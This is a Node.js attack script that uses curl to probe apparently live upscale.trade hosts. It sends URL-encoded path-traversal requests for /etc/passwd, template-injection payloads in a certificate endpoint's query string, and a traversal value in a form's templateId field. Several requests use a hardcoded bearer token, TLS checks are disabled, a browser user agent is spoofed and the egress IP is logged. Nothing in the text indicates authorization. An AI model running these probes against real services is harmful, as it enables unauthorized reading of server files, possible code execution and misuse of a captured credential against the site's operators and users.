const {execFileSync}=require('child_process');
const TOK="eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VySWQiOiI5NTJlZGEwMy1hMmM4LTQ4ZWUtOTcwNS1jMDU5ODc4MjQ1YTkiLCJwdXJwb3NlIjoiYWNjZXNzIiwiaWF0IjoxNzk2NzM5Mzc4LCJleHAiOjE3OTY4MjU3Nzh9.wlK_r5jSYT4mWx9U30YR6iJ-eCm0lwsxPmnJLKek06jIsyzZrCEkwGBvZ0JLngmEGQzqRV3lJJz7_FqokDQMzXJav7TxPrec2LmpUNuB7cXc8ffYfDB8lF73I7USGCV2hipWOjqiW7bhYd8viWQsegou294w_4U5X_yPtzaBdUJ7YPOQRjAzOJ5Nssla0rLP4_pEx4ml5pOBtB0n81lGVUP9-udE793E-f9W1o_tOzN-c74y28sjw0GdoC5Fr0kYoIJcyJxPgA5SqGRYzkD41ZWo7VaF9U3r0NA6g9SOhIfzIUF9xPDiyhH1Sxw0GLQBUTIp4Lco0MkJyCA9blfv_A";
function curl(args,body){
  const a=['-s','-k','--path-as-is','-m','25','-A','Mozilla/5.0','-o','/tmp/body','-w','%{http_code} %{size_download} %{content_type}'];
  if(body!==undefined){a.push('-X','POST','-H','Content-Type: application/json','--data-binary',body);}
  a.push(...args);
  try{const out=execFileSync('curl',a,{encoding:'utf8'}).trim();let b='';try{b=require('fs').readFileSync('/tmp/body','utf8').slice(0,150).replace(/\n/g,' ');}catch(e){}return out+' | '+b;}catch(e){return 'ERR '+String(e).slice(0,120);}
}
const T=[];
function t(label,args,body){T.push([label,args,body]);}
t('trav_api1',['https://app.upscale.trade/api/%2e%2e/%2e%2e/etc/passwd']);
t('trav_assets',['https://app.upscale.trade/assets/%2e%2e/%2e%2e/%2e%2e/etc/passwd']);
t('trav_api2',['https://app.upscale.trade/api/%2e%2e%2f%2e%2e%2fetc%2fpasswd']);
t('trav_landing',['https://upscale.trade/_next/static/%2e%2e%2f%2e%2e%2fetc%2fpasswd']);
t('trav_docs',['https://docs.upscale.trade/_next/static/%2e%2e%2f%2e%2e%2fetc%2fpasswd']);
t('ssti_brace',['https://app.upscale.trade/api/certificates/3e1aea2d-1fe5-45db-9f23-c166a890f463/image?userDisplayName=%7B%7B7*7%7D%7D']);
t('ssti_dollar',['https://app.upscale.trade/api/certificates/3e1aea2d-1fe5-45db-9f23-c166a890f463/image?userDisplayName=%24%7B7*7%7D']);
t('ssti_ejs',['https://app.upscale.trade/api/certificates/3e1aea2d-1fe5-45db-9f23-c166a890f463/image?userDisplayName=%3C%25%3D%207*7%20%25%3E']);
t('chart_trav1',['-H','Authorization: Bearer '+TOK,'https://app.upscale.trade/api/chart-storage/drawings/%2e%2e%2f%2e%2e%2fetc%2fpasswd']);
t('chart_trav2',['-H','Authorization: Bearer '+TOK,'https://app.upscale.trade/api/chart-storage/drawings/..%2f..%2fapp']);
t('form_tmpl',['-H','Authorization: Bearer '+TOK,'https://upscale.trade/api/form'],JSON.stringify({emailFrom:'a@b.co',emailTo:'d@e.co',emailName:'x',subject:'y',templateId:'../../etc/passwd'}));
(async()=>{
 console.log('EGRESS',execFileSync('curl',['-s','-m','10','https://ifconfig.me'],{encoding:'utf8'}).trim());
 for(const [label,args,body] of T){
  console.log('PROBE',label,curl(args,body));
  await new Promise(r=>setTimeout(r,2500));
 }
})();
